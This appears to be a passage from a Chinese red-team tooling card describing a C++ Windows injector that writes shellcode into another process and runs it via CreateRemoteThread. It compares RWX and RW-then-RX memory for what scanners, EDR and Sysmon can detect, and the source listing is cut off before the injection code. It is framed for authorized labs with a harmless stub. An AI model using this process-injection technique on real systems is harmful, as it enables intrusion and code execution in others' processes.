# CreateRemoteThread 远程线程写入并执行 shellcode（R-C2X-15）
语言/运行时：C++17（MSVC x64；可用 MinGW-w64 语法检查） ｜ 平台与架构：Windows 10/11 x64 ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、MSVC 19.3x（VS 2022 17.x 工具集） ｜ 前提与权限：仅已授权的隔离靶场或自有测试虚拟机；注入端与目标同架构（AMD64）；可打开目标进程并具有 `PROCESS_VM_OPERATION`、`PROCESS_VM_WRITE`、`PROCESS_CREATE_THREAD`、`PROCESS_VM_READ`、`PROCESS_QUERY_INFORMATION` 权限；目标非 PPL/受保护进程；shellcode 只使用自备无害测试数据（例如只做 `ret` 或写日志的极小桩，本卡不提供真实恶意 shellcode） ｜ 动作：OpenProcess → IsWow64Process2 架构校验 → VirtualAllocEx（`--mode rwx` 用 `PAGE_EXECUTE_READWRITE`；`--mode rw-then-rx` 先 `PAGE_READWRITE`）→ WriteProcessMemory → 可选 VirtualProtectEx（`PAGE_EXECUTE_READ` 并取回旧保护）→ FlushInstructionCache → CreateRemoteThread → WaitForSingleObject 超时 → 清理（VirtualFreeEx、CloseHandle） ｜ 占位符：`<TARGET_PID>`、`<SHELLCODE_FILE>`、`<LOG_LEVEL>`（D02 公共日志级别占位符） ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-15 的完整可编译 C++17 单文件实现，源文件保存为 `CreateRemoteThread写Shellcode.cpp`（UTF-8 无 BOM）。程序从 `<SHELLCODE_FILE>` 指定的原始字节文件读取自备测试 shellcode，经 `OpenProcess → IsWow64Process2 → VirtualAllocEx → WriteProcessMemory → 可选 VirtualProtectEx → FlushInstructionCache → CreateRemoteThread → WaitForSingleObject → 清理`，把 shellcode 写入 `<TARGET_PID>` 指定的目标进程并以远程线程执行，对照两条内存权限路径：`--mode rwx` 一次申请 `PAGE_EXECUTE_READWRITE`；`--mode rw-then-rx` 先申请 `PAGE_READWRITE`，写完后调用 `VirtualProtectEx` 改成 `PAGE_EXECUTE_READ` 并取回旧保护。默认模式为 `rw-then-rx`，`rwx` 作为基线对照。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：3 个占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写到 `stderr`，退出码 0–4，错误短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节；`<MAX_FRAME>` 属帧协议字段，本卡不使用，shellcode 文件长度上限直接采用 D02 对 `<SHELLCODE_FILE>` 的规定：1 B–16 MiB（16777216 字节），配置 JSON 上限 1 MiB，路径长度上限 260 字符。

安全边界与约定：

- 仅在已授权的隔离靶场、自有测试虚拟机或自有测试进程上运行；不注入系统关键进程（如 `lsass.exe`、`csrss.exe`、`wininit.exe`、`services.exe`、`smss.exe`、`winlogon.exe`、PID 4 的 System 等）、不注入他人设备或生产主机；不写真实 C2 shellcode、不下载载荷、不规避或关闭安全软件；本卡只提供调用链与自备无害测试桩的用法。
- 位数匹配：本卡程序要求注入端与目标进程的有效机器类型均为 `IMAGE_FILE_MACHINE_AMD64`（x64），任一不满足或两者不一致时在分配内存前退出 3（`E_VERIFY`）。32 位/WOW64 目标不在本卡范围。
- shellcode 入口与参数约定：`CreateRemoteThread` 的 `lpStartAddress` 与 `lpParameter` 都传远程分配基址。线程启动后 `rip` 指向 shellcode 首字节，按 Windows x64 调用约定 `rcx` 也等于该基址（`lpParameter`）；shellcode 应为位置无关代码，不依赖宿主模块地址。若自备测试桩需要额外参数，可把参数放在同一分配区的固定偏移或另行分配，并把 `lpParameter` 改为参数地址（本卡代码只演示 `lpParameter = 远程基址` 的约定，改动点在 `CreateRemoteThread` 调用处）。
- shellcode 结束方式：入口函数返回（`ret`）或调用 `ExitThread` 都会结束当前线程（[ExitThread 文档](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-exitthread) 说明显式调用与从线程过程返回都会释放线程栈、把终止状态从 `STILL_ACTIVE` 改为退出码并令线程对象进入有信号状态）；不要调用 `ExitProcess` 或终止进程的 API。多数真实 shellcode 在循环、等待或调用 `ExitThread` 后不返回，因此程序用 `WaitForSingleObject` 带超时等待（默认 5000 ms，可设 100–600000 ms），而不是 `INFINITE`。
- 自备无害测试桩示例：3 字节 `31 C0 C3`（`xor eax,eax; ret`）或 1 字节 `C3`（`ret`），在隔离机可用 PowerShell 生成：`[IO.File]::WriteAllBytes('C:\CSKF\lab\stub.bin', [byte[]](0x31,0xC0,0xC3))`。该桩只让远程线程立即返回并结束，退出码预期为 0，不产生任何网络、文件或进程行为；也可以在自建测试桩里写日志，但不要把真实恶意代码放进 `<SHELLCODE_FILE>`。
- 目标保护：PPL/受保护进程禁止普通进程以 `PROCESS_VM_WRITE`、`PROCESS_CREATE_THREAD`、`PROCESS_VM_OPERATION` 等权限打开（见[进程安全与访问权限](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights) 的 Protected Processes 一节），本卡不做绕过。目标若启用动态代码策略（`ProcessDynamicCodePolicy`/ACG），按[SetProcessMitigationPolicy 文档](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-setprocessmitigationpolicy) 该进程不能生成动态代码或修改现有可执行代码；本卡未在启用 ACG 的目标上实测，失败表现需在隔离靶场观察。
- 日志不含 shellcode 字节内容、令牌或凭据；`msg` 只含 PID、模式、保护常量、字节数、线程 ID、远程地址与 Win32 错误码。

### 两条内存权限路径与「无痕」的边界

两条路径的调用序列只在分配保护与是否调用 `VirtualProtectEx` 上不同：

| 对比项 | `--mode rwx` | `--mode rw-then-rx`（默认） |
| --- | --- | --- |
| `VirtualAllocEx` 的 `flProtect` | `PAGE_EXECUTE_READWRITE`（0x40），一次到位 | `PAGE_READWRITE`（0x04） |
| 写后是否改保护 | 否，整个生命周期保持 RWX（保持 RWX 的变体即在本模式下不调用 `VirtualProtectEx`） | 是，`VirtualProtectEx(PAGE_EXECUTE_READ=0x20)`，`lpflOldProtect` 取回旧值（预期 0x04）并写入日志 |
| 写入期间的页属性 | 私有 RWX | 私有 RW（不可执行，仍可被读取内容） |
| 执行期间的页属性 | 私有 RWX | 私有 RX |
| 内存扫描可见性 | 分配后到释放前一直是 RWX 私有页，按可写可执行页扫描直接命中 | 改保护前是 RW 页；改保护后是 RX 私有页，仍不是 `MEM_IMAGE`，属于「无映像可执行页」，按私有可执行页或模块对照扫描仍能看到 |
| 保护变更遥测 | 无 `VirtualProtectEx` 调用 | 多一次 `VirtualProtectEx`/内核 `NtProtectVirtualMemory` 保护变更；有用户态 API 钩子或内核回调/ETW-TI 消费能力的 EDR 可记录，普通 Sysmon 没有对应事件 |
| 时序窗口 | RWX 从分配持续到释放；若 shellcode 不返回，窗口可持续到目标退出 | RW 窗口（分配→写入→改保护）与 RX 窗口（改保护→建线程）较短；线程结束后本卡立即释放，窗口更短；若 shellcode 不返回或等待超时，RX 页留在目标中直到线程结束或目标退出 |
| Sysmon 8/10 | 同样产生 `CreateRemoteThread` 与 `ProcessAccess` | 同样产生 `CreateRemoteThread` 与 `ProcessAccess`；事件 8 的 `StartAddress` 仍在私有分配内，`StartModule`/`StartFunction` 推断为空 |

结论按事实写成一句：改用 `rw-then-rx` **不会消除内存扫描与内核遥测，只改变部分事件组合**。两种模式都会留下 `OpenProcess`（Sysmon 10，本卡请求掩码 `0x43A`）、跨进程内存写入与 `CreateRemoteThread`（Sysmon 8）；`rw-then-rx` 的收益只是避免长期 RWX 页、把「RWX 私有页」换成「私有 RX 页 + 一次保护变更事件」，代价是可能多出 `VirtualProtectEx` 遥测与失败分支。shellcode 位于匿名私有分配而非映像文件映射，因此不产生模块加载（Sysmon 7）事件，也不进入 PEB 模块列表；但它仍是有地址、有页属性、可被 `VirtualQueryEx`/`ReadProcessMemory` 枚举与读取的私有可执行内存。本卡不声称「无痕」。

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，默认 `1234`；十进制正整数，避开 PID 4 等系统进程 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 目标测试进程 PID；0、4、当前进程 PID 被拒绝退出 1 |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节文件 1 B–16 MiB，路径 ≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害测试桩文件；程序读取后校验非空、长度与读取字节数 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别的日志不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有的程序选项（不是 D02 占位符）：`--mode rwx|rw-then-rx`（默认 `rw-then-rx`）、`--wait-ms 100..600000`（默认 `5000`）、`--selftest`（只校验配置、shellcode 文件与日志格式，不打开进程、不注入）、`--help`（打印用法退出 0）。`--mode` 与 `--wait-ms` 只从命令行读取，不提供环境变量与 JSON 字段。

隔离靶场用的 `cskf.json` 示例（仅这三个字段）：

```json
{
  "target_pid": 1234,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；`target_pid` 换成自建测试进程的实际 PID，`shellcode_file` 指向自备无害测试桩；该文件不含真实令牌、凭据与主机信息，测试后删除，不提交入库；`shellcode_file` 为 UTF-8 字符串，非 ASCII 路径建议经此 JSON 提供（命令行与环境变量在 Windows 下按 ANSI 代码页传入，非 ASCII 路径可能无法按 UTF-8 解析）。
检测/噪声：读取本文件本身不产生目标侧改动；配置内容不写入日志（`msg` 只含 PID、模式、超时、日志级别与载荷路径），未知字段只记一次计数告警，不打印字段值。

注入示例（只在隔离靶场当前会话临时设置，不写入用户级或系统级环境变量）：`CSKF_TARGET_PID=1234`、`CSKF_SHELLCODE_FILE=C:\CSKF\lab\stub.bin`、`CSKF_LOG_LEVEL=DEBUG`（PowerShell 用 `$env:CSKF_TARGET_PID='1234'`，Bash 用 `export CSKF_TARGET_PID=1234`）；编译宏示例 `cl ... /DCSKF_TARGET_PID_DEFAULT=1234 /DCSKF_SHELLCODE_FILE_DEFAULT=\"C:\\CSKF\\lab\\stub.bin\" /DCSKF_LOG_LEVEL_DEFAULT=\"INFO\"`（Bash 下单引号包住含双引号的宏值）。优先级示例：`--pid 4321` 覆盖 `CSKF_TARGET_PID=1234`，后者覆盖 JSON 的 `target_pid` 与宏默认值；`CSKF_TARGET_PID=abc` 退出 3（`E_VERIFY`），`--pid abc` 退出 1（`E_ARG`）。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `rtinject`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字节），可选 `err`、`bytes`（仅 `payload.loaded` 写文件字节数、`write.ok` 写实际写入字节数）、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`payload.load`、`payload.loaded`、`fatal`、`selftest.begin`、`selftest.log`、`selftest.ok`、`openprocess.ok`、`openprocess.fail`、`arch.ok`、`arch.fail`、`alloc.ok`、`alloc.fail`、`write.ok`、`write.fail`、`protect.ok`、`protect.skip`、`protect.fail`、`flush.ok`、`flush.warn`、`thread.created`、`thread.create_fail`、`thread.wait`、`thread.probe`、`thread.exited`、`cleanup.freed`、`cleanup.skip`。

一条虚构的 `rw-then-rx` 自检与注入流程日志示例（时间戳、PID、线程 ID 与地址为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"rtinject","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=1234 mode=rw-then-rx wait_ms=5000 log_level=INFO payload=./payload/shellcode.bin"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"rtinject","event":"payload.loaded","session_id":"","task_id":"","rc":0,"msg":"shellcode loaded: 3 bytes","bytes":3,"duration_ms":1}
{"ts":"2026-12-22T08:00:00.160Z","level":"INFO","component":"rtinject","event":"alloc.ok","session_id":"","task_id":"","rc":0,"msg":"remote memory allocated: protect=PAGE_READWRITE (0x04) size=3","duration_ms":1}
{"ts":"2026-12-22T08:00:00.171Z","level":"INFO","component":"rtinject","event":"protect.ok","session_id":"","task_id":"","rc":0,"msg":"remote protection changed: old=0x4 new=0x20 (PAGE_EXECUTE_READ)","duration_ms":1}
{"ts":"2026-12-22T08:00:00.173Z","level":"INFO","component":"rtinject","event":"thread.created","session_id":"","task_id":"","rc":0,"msg":"remote thread created: tid=4321 start=0x1F0000 param=0x1F0000","duration_ms":1}
{"ts":"2026-12-22T08:00:00.175Z","level":"INFO","component":"rtinject","event":"thread.exited","session_id":"","task_id":"","rc":0,"msg":"remote thread exited: code=0x0"}
{"ts":"2026-12-22T08:00:00.176Z","level":"INFO","component":"rtinject","event":"cleanup.freed","session_id":"","task_id":"","rc":0,"msg":"remote allocation released with MEM_RELEASE","duration_ms":1}
```
条件：仅在已授权隔离靶场运行；日志写到 `stderr`，需要留存时由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；排查时按 `event`、`level`、`rc`、`err` 过滤。日志不含 shellcode 内容与凭据，但 `msg` 含 PID、载荷路径、远程地址与线程 ID，属于本机操作留痕；被重定向到文件时该文件的创建/写入由调用方 shell 触发。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | 正常完成（线程已终止且远程内存已释放）；`--help`；`--selftest` 成功；等待超时后探测发现线程刚好结束并成功清理 |
| 1 | `E_ARG` | 未知参数、缺值、`--mode` 非 `rwx`/`rw-then-rx`、`--wait-ms` 越界或非十进制、`--pid` 非十进制或为 0/4/当前进程 PID、`--config`/`--shellcode` 为空、shellcode 或配置路径非法 UTF-8/超过 260 字符、`log_level` 非枚举、显式配置不存在或不可读、默认配置不可读（非拒绝）、JSON `target_pid` 为负数或超过 uint32 |
| 1 | `E_NOT_FOUND` | `<SHELLCODE_FILE>` 指向的文件不存在（`ERROR_FILE_NOT_FOUND`/`ERROR_PATH_NOT_FOUND`） |
| 2 | `E_TIMEOUT` | `WaitForSingleObject` 超时且探测线程仍在运行（`STILL_ACTIVE`）：跳过 `VirtualFreeEx`、关闭句柄、退出 2 |
| 2 | `E_INTERNAL` | `OpenProcess` 非权限/非参数错误；`IsWow64Process2` 非权限错误；`VirtualAllocEx`/`WriteProcessMemory`/`VirtualProtectEx`/`CreateRemoteThread` 非权限错误；`WaitForSingleObject` 失败；`VirtualFreeEx` 失败且目标进程仍存活；shellcode 读取 I/O 错误；意外异常 |
| 3 | `E_JSON` | JSON 配置文件为空、超过 1 MiB、带 UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层不是对象、对象结束后有多余内容 |
| 3 | `E_VERIFY` | 环境变量 `CSKF_TARGET_PID` 非十进制整数；JSON 字段类型不符（`target_pid` 非数字、`shellcode_file`/`log_level` 非字符串）或 `target_pid` 为小数/指数；注入端非 x64 或与目标架构不一致；shellcode 为空或超过 16 MiB；`WriteProcessMemory` 短写 |
| 4 | `E_PERM` | `OpenProcess` 返回 `ERROR_ACCESS_DENIED`（含权限不足、PPL/受保护进程）；`IsWow64Process2`、内存或线程 API 返回拒绝访问；shellcode 文件或默认配置读取被拒 |

## 代码单元：完整可编译源码

下面一个代码块是完整可编译单元，保存为 `CreateRemoteThread写Shellcode.cpp`（UTF-8 无 BOM），只依赖 Windows SDK 的 `windows.h`、`wow64apiset.h` 与 `kernel32.lib`，不依赖卡内未给出的自定义头文件、脚本或二进制；代码逐段注释了配置合并、JSON 校验、每一步 Win32 调用、`GetLastError` 分支、超时处理与 RAII/手工清理顺序。

```cpp
// CreateRemoteThread写Shellcode.cpp
// R-C2X-15：用远程线程向目标进程写入并执行自备 shellcode（C++17，Windows x64）
// 主流程：
//   OpenProcess（PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION | PROCESS_VM_OPERATION |
//                PROCESS_VM_READ | PROCESS_VM_WRITE，合计 0x43A）
//   -> IsWow64Process2 校验注入端与目标均为 x64
//   -> VirtualAllocEx（--mode rwx 用 PAGE_EXECUTE_READWRITE；--mode rw-then-rx 先 PAGE_READWRITE）
//   -> WriteProcessMemory 写入 shellcode
//   -> [仅 rw-then-rx] VirtualProtectEx(PAGE_EXECUTE_READ) 并取回旧保护
//   -> FlushInstructionCache
//   -> CreateRemoteThread(lpStartAddress = 远程基址, lpParameter = 远程基址)
//   -> WaitForSingleObject(超时)
//   -> VirtualFreeEx(MEM_RELEASE) / CloseHandle 清理
//
// 配置注入（R-C2X-D02）：
//   命令行 --pid/--shellcode/--log-level/--config > 环境变量 CSKF_TARGET_PID / CSKF_SHELLCODE_FILE /
//   CSKF_LOG_LEVEL / CSKF_CONFIG > JSON 配置文件字段 target_pid / shellcode_file / log_level >
//   编译期默认宏 CSKF_*_DEFAULT。日志为 JSON Lines，写到 stderr；退出码 0–4。
//
// 安全边界：仅用于已授权隔离靶场、自有测试虚拟机或自有测试进程；不注入系统关键进程、他人进程；
// 不提供真实恶意 shellcode、不下载载荷；<SHELLCODE_FILE> 只放自备无害测试桩（例如 x64 的
// 31 C0 C3：xor eax,eax; ret，或直接 C3：ret）。本卡不包含任何真实 C2/shellcode 代码。
// shellcode 约定：x64 位置无关代码，线程入口地址 = 远程分配基址，RCX = lpParameter = 远程基址；
// 执行完必须返回（ret）或调用 ExitThread 结束当前线程，不能调用 ExitProcess；未处理异常会按
// Windows 默认策略终止目标进程。

#ifndef _WIN32_WINNT
#define _WIN32_WINNT 0x0A00  // IsWow64Process2 需要 Windows 10 1709+（SDK 以 _WIN32_WINNT >= 0x0A00 声明）
#endif
#ifndef WIN32_LEAN_AND_MEAN
#define WIN32_LEAN_AND_MEAN
#endif
#ifndef NOMINMAX
#define NOMINMAX
#endif

#include <windows.h>
#include <wow64apiset.h>

#include <algorithm>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <exception>
#include <map>
#include <set>
#include <string>
#include <vector>

// ---------------- 编译期默认值（仅隔离靶场示例，运行时由命令行/环境变量/JSON 覆盖） ----------------
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234u  // D02 <TARGET_PID> 默认值，仅示意；避开 PID 4 等系统进程
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"  // D02 <SHELLCODE_FILE> 默认值
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"  // D02 <LOG_LEVEL> 默认值
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"  // D02 <CONFIG_FILE> 默认入口
#endif

namespace {

constexpr const char* kComponent = "rtinject";                 // D02 日志 component：小写短名，本卡固定
constexpr size_t kMaxPayloadBytes = 16u * 1024u * 1024u;       // D02 <SHELLCODE_FILE> 上限 16 MiB
constexpr size_t kMaxConfigBytes = 1024u * 1024u;              // D02 <CONFIG_FILE> 上限 1 MiB
constexpr size_t kMaxPathChars = 260;                          // D02 path 类型长度上限（宽字符数）
constexpr size_t kMaxMsgBytes = 256;                           // D02 msg 单行长度上限
constexpr int kMaxJsonDepth = 16;                              // 手写 JSON 解析深度上限，防深嵌套输入
constexpr uint32_t kDefaultWaitMs = 5000;                      // 远程线程等待默认值（毫秒）
constexpr uint32_t kMinWaitMs = 100;
constexpr uint32_t kMaxWaitMs = 600000;

enum Mode { kModeRwx = 0, kModeRwThenRx = 1 };

enum LogLevelValue { kDebug = 0, kInfo = 1, kWarn = 2, kError = 3 };
int g_log_level = kInfo;  // 配置解析完成前按 INFO 过滤；解析完成后按 <LOG_LEVEL> 更新

// ---------------- 时间与十六进制小工具 ----------------
std::string utc_now_ms() {
    FILETIME ft;
    GetSystemTimePreciseAsFileTime(&ft);  // Win8+，UTC 100ns 精度
    SYSTEMTIME st;
    FileTimeToSystemTime(&ft, &st);       // FileTimeToSystemTime 输出 UTC
    char buf[40];
    std::snprintf(buf, sizeof(buf), "%04u-%02u-%02uT%02u:%02u:%02u.%03uZ",
                  static_cast<unsigned>(st.wYear), static_cast<unsigned>(st.wMonth),
                  static_cast<unsigned>(st.wDay), static_cast<unsigned>(st.wHour),
                  static_cast<unsigned>(st.wMinute), static_cast<unsigned>(st.wSecond),
                  static_cast<unsigned>(st.wMilliseconds));
    return std::string(buf);
}

std::string hex_ul(unsigned long v) {
    char buf[32];
    std::snprintf(buf, sizeof(buf), "0x%lX", v);
    return std::string(buf);
}

int elapsed_ms(ULONGLONG start) {
    ULONGLONG d = GetTickCount64() - start;
    return d > 0x7FFFFFFFull ? 0x7FFFFFFF : static_cast<int>(d);
}

// Win32 错误码到短名的映射；仅用于日志可读性，未知错误码输出 ERROR_<n>
const char* win32_name(DWORD e) {
    switch (e) {
        case ERROR_SUCCESS: return "ERROR_SUCCESS";
        case ERROR_FILE_NOT_FOUND: return "ERROR_FILE_NOT_FOUND";
        case ERROR_PATH_NOT_FOUND: return "ERROR_PATH_NOT_FOUND";
        case ERROR_ACCESS_DENIED: return "ERROR_ACCESS_DENIED";
        case ERROR_INVALID_HANDLE: return "ERROR_INVALID_HANDLE";
        case ERROR_NOT_ENOUGH_MEMORY: return "ERROR_NOT_ENOUGH_MEMORY";
        case ERROR_OUTOFMEMORY: return "ERROR_OUTOFMEMORY";
        case ERROR_INVALID_PARAMETER: return "ERROR_INVALID_PARAMETER";
        case ERROR_PARTIAL_COPY: return "ERROR_PARTIAL_COPY";
        case ERROR_NOACCESS: return "ERROR_NOACCESS";
        case ERROR_PROCESS_ABORTED: return "ERROR_PROCESS_ABORTED";
        default: return "";
    }
}

std::string win32_desc(DWORD e) {
    const char* n = win32_name(e);
    if (n[0] != '\0') return std::string(n) + " (" + std::to_string(e) + ")";
    return "win32=" + std::to_string(e);
}

// ---------------- UTF-8 与 JSON 转义 ----------------
bool is_valid_utf8(const std::string& s) {
    size_t i = 0;
    while (i < s.size()) {
        const unsigned char c = static_cast<unsigned char>(s[i]);
        if (c < 0x80) { ++i; continue; }
        int cont = 0;
        uint32_t cp = 0;
        if ((c & 0xE0) == 0xC0) { cont = 1; cp = c & 0x1Fu; if (cp < 2) return false; }
        else if ((c & 0xF0) == 0xE0) { cont = 2; cp = c & 0x0Fu; }
        else if ((c & 0xF8) == 0xF0) { cont = 3; cp = c & 0x07u; if (cp > 4) return false; }
        else return false;
        if (i + static_cast<size_t>(cont) >= s.size()) return false;
        for (int k = 1; k <= cont; ++k) {
            const unsigned char cc = static_cast<unsigned char>(s[i + k]);
            if ((cc & 0xC0) != 0x80) return false;
            cp = (cp << 6) | (cc & 0x3Fu);
        }
        if (cont == 2 && (cp < 0x800u || (cp >= 0xD800u && cp <= 0xDFFFu))) return false;
        if (cont == 3 && (cp < 0x10000u || cp > 0x10FFFFu)) return false;
        i += static_cast<size_t>(cont) + 1;
    }
    return true;
}

// 把任意字节串转成合法 JSON 字符串内容；合法 UTF-8 原样保留，非法 UTF-8 字节转 \u00XX
std::string json_escape(const std::string& s) {
    const bool utf8_ok = is_valid_utf8(s);
    std::string out;
    out.reserve(s.size() + 16);
    for (unsigned char c : s) {
        switch (c) {
            case '"': out += "\\\""; break;
            case '\\': out += "\\\\"; break;
            case '\b': out += "\\b"; break;
            case '\f': out += "\\f"; break;
            case '\n': out += "\\n"; break;
            case '\r': out += "\\r"; break;
            case '\t': out += "\\t"; break;
            default:
                if (c < 0x20 || (!utf8_ok && c >= 0x80)) {
                    char buf[8];
                    std::snprintf(buf, sizeof(buf), "\\u%04X", static_cast<unsigned>(c));
                    out += buf;
                } else {
                    out.push_back(static_cast<char>(c));
                }
                break;
        }
    }
    return out;
}

// 日志文本单行化并按字节上限截断；截断点回退到 UTF-8 字符边界，避免产生半个字符
std::string one_line_truncate(const std::string& s, size_t max_bytes) {
    std::string t;
    t.reserve(std::min(s.size(), max_bytes));
    for (char ch : s) {
        t.push_back((ch == '\r' || ch == '\n') ? ' ' : ch);
        if (t.size() >= max_bytes + 1) break;  // 先只收有限字节，避免超长输入占内存
    }
    if (t.size() > max_bytes) {
        size_t cut = max_bytes >= 3 ? max_bytes - 3 : 0;
        while (cut > 0 && (static_cast<unsigned char>(t[cut]) & 0xC0) == 0x80) --cut;
        t.resize(cut);
        t += "...";
    }
    return t;
}

// ---------------- D02 JSON Lines 日志 ----------------
std::string build_log_line(const char* level, const std::string& event, int rc, const std::string& msg,
                           const std::string& err, int bytes, int duration_ms) {
    std::string line;
    line.reserve(320);
    line += "{\"ts\":\"";
    line += utc_now_ms();
    line += "\",\"level\":\"";
    line += level;
    line += "\",\"component\":\"";
    line += kComponent;
    line += "\",\"event\":\"";
    line += json_escape(event);
    line += "\",\"session_id\":\"\",\"task_id\":\"\",\"rc\":";
    line += std::to_string(rc);
    line += ",\"msg\":\"";
    line += json_escape(one_line_truncate(msg, kMaxMsgBytes));
    line += "\"";
    if (!err.empty()) {
        line += ",\"err\":\"";
        line += json_escape(one_line_truncate(err, 400));
        line += "\"";
    }
    if (bytes >= 0) {
        line += ",\"bytes\":";
        line += std::to_string(bytes);
    }
    if (duration_ms >= 0) {
        line += ",\"duration_ms\":";
        line += std::to_string(duration_ms);
    }
    line += "}";
    return line;
}

int level_value(const char* level) {
    if (std::strcmp(level, "DEBUG") == 0) return kDebug;
    if (std::strcmp(level, "INFO") == 0) return kInfo;
    if (std::strcmp(level, "WARN") == 0) return kWarn;
    return kError;
}

void emit_log(const char* level, const std::string& event, int rc, const std::string& msg,
              const std::string& err = std::string(), int bytes = -1, int duration_ms = -1) {
    if (level_value(level) < g_log_level) return;  // 低于当前日志级别的事件不写
    const std::string line = build_log_line(level, event, rc, msg, err, bytes, duration_ms);
    std::fwrite(line.data(), 1, line.size(), stderr);
    std::fputc('\n', stderr);
    std::fflush(stderr);  // 退出前每行都落盘，避免 stderr 重定向时丢尾行
}

std::string err_code(const char* code, const std::string& reason) {
    return std::string(code) + ": " + reason;
}

std::string err_win(const char* code, const std::string& reason, DWORD e) {
    return std::string(code) + ": " + reason + " (" + win32_desc(e) + ")";
}

// ---------------- 手写最小 JSON 解析器（仅用于扁平配置对象与日志自检） ----------------
struct JsonValue {
    enum class Type { String, Number, Bool, Null, Other };
    Type type = Type::Null;
    std::string text;  // String 为解码后的 UTF-8 内容；Number 为原始数字 token
};

class JsonReader {
public:
    explicit JsonReader(const std::string& s) : s_(s) {}

    // 解析顶层对象；known 内的字段收进 out，其余字段计数到 unknown（不输出字段值）
    bool parse_top(std::map<std::string, JsonValue>& out, const std::set<std::string>& known, size_t& unknown) {
        ws();
        if (pos_ >= s_.size() || s_[pos_] != '{') return fail("top-level value is not an object");
        if (!parse_object(&out, &known, &unknown)) return false;
        ws();
        if (pos_ != s_.size()) return fail("trailing characters after top-level object");
        return true;
    }

    const std::string& error() const { return err_; }

private:
    const std::string& s_;
    size_t pos_ = 0;
    int depth_ = 0;  // 当前容器嵌套层数，parse_object/parse_array 各自增减
    std::string err_;

    bool fail(const char* m) {
        if (err_.empty()) err_ = m;
        return false;
    }

    void ws() {
        while (pos_ < s_.size()) {
            const char c = s_[pos_];
            if (c == ' ' || c == '\t' || c == '\r' || c == '\n') ++pos_;
            else break;
        }
    }

    bool parse_hex4(unsigned& v) {
        if (pos_ + 4 > s_.size()) return fail("truncated \\u escape");
        v = 0;
        for (int i = 0; i < 4; ++i) {
            const char c = s_[pos_++];
            v <<= 4;
            if (c >= '0' && c <= '9') v |= static_cast<unsigned>(c - '0');
            else if (c >= 'a' && c <= 'f') v |= static_cast<unsigned>(c - 'a' + 10);
            else if (c >= 'A' && c <= 'F') v |= static_cast<unsigned>(c - 'A' + 10);
            else return fail("invalid hex digit in \\u escape");
        }
        return true;
    }

    static void append_utf8(std::string& out, uint32_t cp) {
        if (cp < 0x80) {
            out.push_back(static_cast<char>(cp));
        } else if (cp < 0x800) {
            out.push_back(static_cast<char>(0xC0 | (cp >> 6)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else if (cp < 0x10000) {
            out.push_back(static_cast<char>(0xE0 | (cp >> 12)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        } else {
            out.push_back(static_cast<char>(0xF0 | (cp >> 18)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 12) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | ((cp >> 6) & 0x3F)));
            out.push_back(static_cast<char>(0x80 | (cp & 0x3F)));
        }
    }

    bool parse_string(std::string& out) {
        if (pos_ >= s_.size() || s_[pos_] != '"') return fail("expected string");
        ++pos_;
        out.clear();
        while (pos_ < s_.size()) {
